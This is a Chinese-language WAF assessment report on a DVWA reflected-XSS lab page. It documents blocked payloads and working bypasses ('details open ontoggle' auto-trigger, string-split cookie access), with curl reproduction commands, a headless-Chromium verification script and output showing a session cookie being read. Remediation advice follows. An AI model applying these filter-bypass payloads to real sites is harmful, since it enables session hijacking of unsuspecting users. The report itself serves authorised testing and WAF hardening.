# DVWA 反射型 XSS WAF 评估报告（当前状态）

## 1. 目标与授权

- 目标：`http://192.168.123.172/dvwa/vulnerabilities/xss_r/`
- 授权引用：目标与 WAF 均属用户自有，聊天中明确授权测试；范围仅限该主机该路径
- 测试时间：2026-12-12
- 测试环境：DVWA，前置 Pingora AI WAF，`security=low`
- 登录凭据：`admin / password`（用户提供）
- 说明：DVWA 反射型 XSS 页面本身按设计存在漏洞；本报告记录 **WAF 当前仍被绕过的问题**。

## 2. 结论

WAF 拦截了常规 XSS payload（`<script>`、`<img onerror>`、`onfocus`、`onclick` 等），但存在可执行绕过：

1. **`<details open ontoggle=...>` 未被拦截**：`ontoggle` 不在事件黑名单中，`open` 使事件在页面加载时自动触发。
2. **`document.cookie` 被关键字拦截**，但 `window['docu'+'ment']['coo'+'kie']` 通过字符串拆分绕过。
3. 无头 Chromium 已验证 JS 执行并读取 Cookie：
   - 标题被改为 `192.168.123.172` / 完整 URL；
   - 读取到 `PHPSESSID=...; security=low`。

## 3. 环境与登录

| 项 | 值 |
| --- | --- |
| Web | Apache 2.4.23 (Win32) / PHP 5.4.45 |
| 应用 | DVWA，`security=low` |
| WAF | Pingora，AI 检测；拦截页 `403 Request blocked by WAF.` |
| 系统 | Windows，主机名 `HIMOBRINE` |

登录：GET `/dvwa/login.php` 取 `user_token` → POST 登录；`security=low` 通过 Cookie 设置。

反射点：`<pre>Hello <?php echo $_GET['name']; ?></pre>`。

## 4. WAF 拦截基线（403）

| payload | 结果 |
| --- | --- |
| `<script>alert(1)</script>` | 403 |
| `<img src=x onerror=alert(1)>` | 403 |
| `<svg onload=alert(1)>` | 403 |
| `<iframe src=javascript:alert(1)>` | 403 |
| `<object data=javascript:alert(1)>` | 403 |
| `<meta http-equiv=refresh ...>` | 403 |
| `<ScRiPt>` / `<script >` / `<img/src=...>` | 403 |
| 无 `>` 结尾的 `<img ...` / `<svg ...` | 403 |
| 编码 `%3Cscript%3E` / 实体 `&lt;script&gt;` | 403 |
| `onfocus` / `onclick` / `onmouseover` | 403 |
| `<details open ontoggle=alert(1)>` | 403（`alert` 关键字） |
| `document.cookie` 直写 | 403 |

## 5. 绕过（核心）

### 5.1 `<details open ontoggle=...>` 自动触发

```html
<details open ontoggle=document.title=1>
```

- WAF 未将 `ontoggle` 列为危险事件；
- `<details open>` 在页面加载时自动展开并触发 `ontoggle`；
- curl（Chrome UA）返回 **200 且原样反射**。

### 5.2 Cookie 关键字绕过

`document.cookie` 会被 WAF 拦截，但字符串拆分不拦：

```html
<details open ontoggle=document.title=window['docu'+'ment']['coo'+'kie']>
```

| 用例 | 结果 |
| --- | --- |
| `ontoggle=document.title=document.domain` | 200 |
| `ontoggle=document.title=document.URL` | 200 |
| `ontoggle=document.title=window['docu'+'ment']['coo'+'kie']` | **200** |

## 6. 无头 Chromium 验证

| 用例 | 标题结果 |
| --- | --- |
| 基线 `?name=hello` | DVWA 正常标题 |
| 直接 `<script>...` | `403 Forbidden` |
| `<details open ontoggle=alert(1)>` | `403 Forbidden` |
| `<details open ontoggle=document.title=1>` | **`1`** |
| `<details open ontoggle=document.title=document.domain>` | **`192.168.123.172`** |
| `<details open ontoggle=document.title=window[...]...` | **`PHPSESSID=o3lm0cj59ff2676iek9hbbat12; security=low`** |

即：反射型 XSS 可执行任意 JS，并可读取当前用户 Cookie。

## 7. 影响

- 反射型 XSS 可利用，攻击者可构造链接诱导用户点击。
- 可读取 `document.cookie`，导致会话劫持（PHPSESSID / security）。
- 可冒用当前用户执行操作、发起进一步攻击。
- 由于 `alert` 被拦，简单弹窗 PoC 会失败，但 `document.title`、DOM 操作、外带请求等均可执行。

## 8. 复现

```bash
# 基线（200）
curl -s -b dvwa.jar \
  "http://192.168.123.172/dvwa/vulnerabilities/xss_r/?name=hello"

# 常规 payload（403）
curl -s -o /dev/null -w "%{http_code}\n" -b dvwa.jar \
  --get --data-urlencode "name=<script>alert(1)</script>" \
  "http://192.168.123.172/dvwa/vulnerabilities/xss_r/"

# ontoggle 绕过（200）
curl -s -b dvwa.jar \
  --get --data-urlencode "name=<details open ontoggle=document.title=1>" \
  "http://192.168.123.172/dvwa/vulnerabilities/xss_r/"

# Cookie 读取绕过（200）
curl -s -b dvwa.jar \
  --get --data-urlencode "name=<details open ontoggle=document.title=window['docu'+'ment']['coo'+'kie']>" \
  "http://192.168.123.172/dvwa/vulnerabilities/xss_r/"
```

浏览器打开对应 URL 即触发；无头浏览器自动化见附录 A。

## 9. 修复建议

1. **事件黑名单补齐**：`ontoggle`、`onbeforetoggle`、`onanimationstart`、`ontransitionend`、`onpointerover` 等一并拦截，不能只覆盖常见事件。
2. **不依赖事件黑名单**：对 `<details>`、`<x>` 等任意标签的 `on*` 属性统一按正则拦截；或直接禁止反射内容中的标签。
3. **关键字检测归一化**：`window['docu'+'ment']['coo'+'kie']` 说明不能只匹配 `document.cookie` 原文；需检测 `cookie` 访问语义或直接拦截 `window[`/`document[` 组合。
4. **应用侧根因**：对 `name` 做 HTML 转义（`htmlspecialchars`），或直接使用 `textContent`。
5. **CSP**：禁止 inline script，降低 XSS 成功后的危害。

## 10. 证据与脚本

| 文件 | 内容 |
| --- | --- |
| `report/dvwa_xss_r_test.py` | 无头 Chromium 自动化验证（附录 A） |
| `report/dvwa_xss_r_output.txt` | 执行结果（附录 B） |
| `report/dvwa_xss_r_bypass_evidence.txt` | 直接 payload 403 vs ontoggle 200、Cookie 绕过 |
| `report/dvwa_xss_r_evidence.txt` | 常规拦截用例与 `<x>` 放行对照 |
| `report/report.md` | 本报告 |
| `report/report_dvwa_xss_dom_v1.md` | 上一版 DOM XSS 报告（归档） |

---

## 附录 A：验证脚本 `dvwa_xss_r_test.py`

```python
#!/usr/bin/env python3
"""DVWA reflected-XSS WAF bypass test with headless Chromium.

Findings:
  * <script>/onerror payloads are blocked;
  * <details open ontoggle=...> is not blocked and fires automatically;
  * document.cookie is blocked, but window['docu'+'ment']['coo'+'kie'] works.

Outputs: report/dvwa_xss_r_output.txt
"""
import json
import re
import subprocess
import time
import urllib.parse
import urllib.request

BASE = "http://192.168.123.172/dvwa/vulnerabilities/xss_r/"
OUT = "/root/Desktop/baji/report/dvwa_xss_r_output.txt"
PORT = 9522


def http(method, path, data=None):
    url = f"http://127.0.0.1:{PORT}{path}"
    body = json.dumps(data).encode() if data is not None else None
    req = urllib.request.Request(url, data=body, method=method,
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.loads(r.read().decode())


def get_phpsessid():
    m = re.search(r"PHPSESSID\s+(\w+)", open("/tmp/nj.jar").read())
    if not m:
        raise SystemExit("PHPSESSID not found")
    return m.group(1)


def main():
    sessid = get_phpsessid()
    driver = subprocess.Popen(
        ["chromedriver", f"--port={PORT}", "--no-sandbox"],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    )
    time.sleep(1.5)
    try:
        caps = {"capabilities": {"alwaysMatch": {
            "browserName": "chrome",
            "goog:chromeOptions": {"args": [
                "--headless=new", "--no-sandbox", "--disable-gpu",
                "--disable-dev-shm-usage",
            ]},
        }}}
        sid = http("POST", "/session", caps)["value"]["sessionId"]
        http("POST", f"/session/{sid}/url", {"url": "http://192.168.123.172/dvwa/login.php"})
        time.sleep(0.3)
        for n, v in (("PHPSESSID", sessid), ("security", "low")):
            http("POST", f"/session/{sid}/cookie", {"cookie": {
                "name": n, "value": v, "domain": "192.168.123.172", "path": "/",
            }})

        payloads = [
            ("baseline", "hello", "DVWA"),
            ("direct_script", "<script>document.title='DIRECT_OK'</script>", "403"),
            ("ontoggle_alert", "<details open ontoggle=alert(1)>", "403"),
            ("ontoggle_title", "<details open ontoggle=document.title=1>", "1"),
            ("ontoggle_domain", "<details open ontoggle=document.title=document.domain>", "192.168.123.172"),
            ("ontoggle_cookie", "<details open ontoggle=document.title=window['docu'+'ment']['coo'+'kie']>", "PHPSESSID="),
        ]
        lines = []
        for name, payload, expect in payloads:
            http("POST", f"/session/{sid}/url", {"url": "about:blank"})
            time.sleep(0.2)
            url = BASE + "?name=" + urllib.parse.quote(payload)
            http("POST", f"/session/{sid}/url", {"url": url})
            time.sleep(0.8)
            title = http("POST", f"/session/{sid}/execute/sync", {
                "script": "return document.title", "args": [],
            })["value"]
            ok = expect in (title or "")
            line = f"{name:16} expect={expect:16} title={title!r} {'PASS' if ok else 'NO'}"
            print(line)
            lines.append(line)

        http("DELETE", f"/session/{sid}")
        with open(OUT, "w") as fh:
            fh.write("# DVWA reflected XSS bypass\n\n" + "\n".join(lines) + "\n")
        print("\nwritten:", OUT)
    finally:
        driver.terminate()
        try:
            driver.wait(timeout=5)
        except Exception:
            driver.kill()


if __name__ == "__main__":
    main()
```

## 附录 B：执行结果

```text
baseline         expect=DVWA             title='Vulnerability: Reflected Cross Site Scripting (XSS) :: Damn Vulnerable Web Application (DVWA)' PASS
direct_script    expect=403              title='403 Forbidden' PASS
ontoggle_alert   expect=403              title='403 Forbidden' PASS
ontoggle_title   expect=1                title='1' PASS
ontoggle_domain  expect=192.168.123.172  title='192.168.123.172' PASS
ontoggle_cookie  expect=PHPSESSID=       title='PHPSESSID=o3lm0cj59ff2676iek9hbbat12; security=low' PASS
```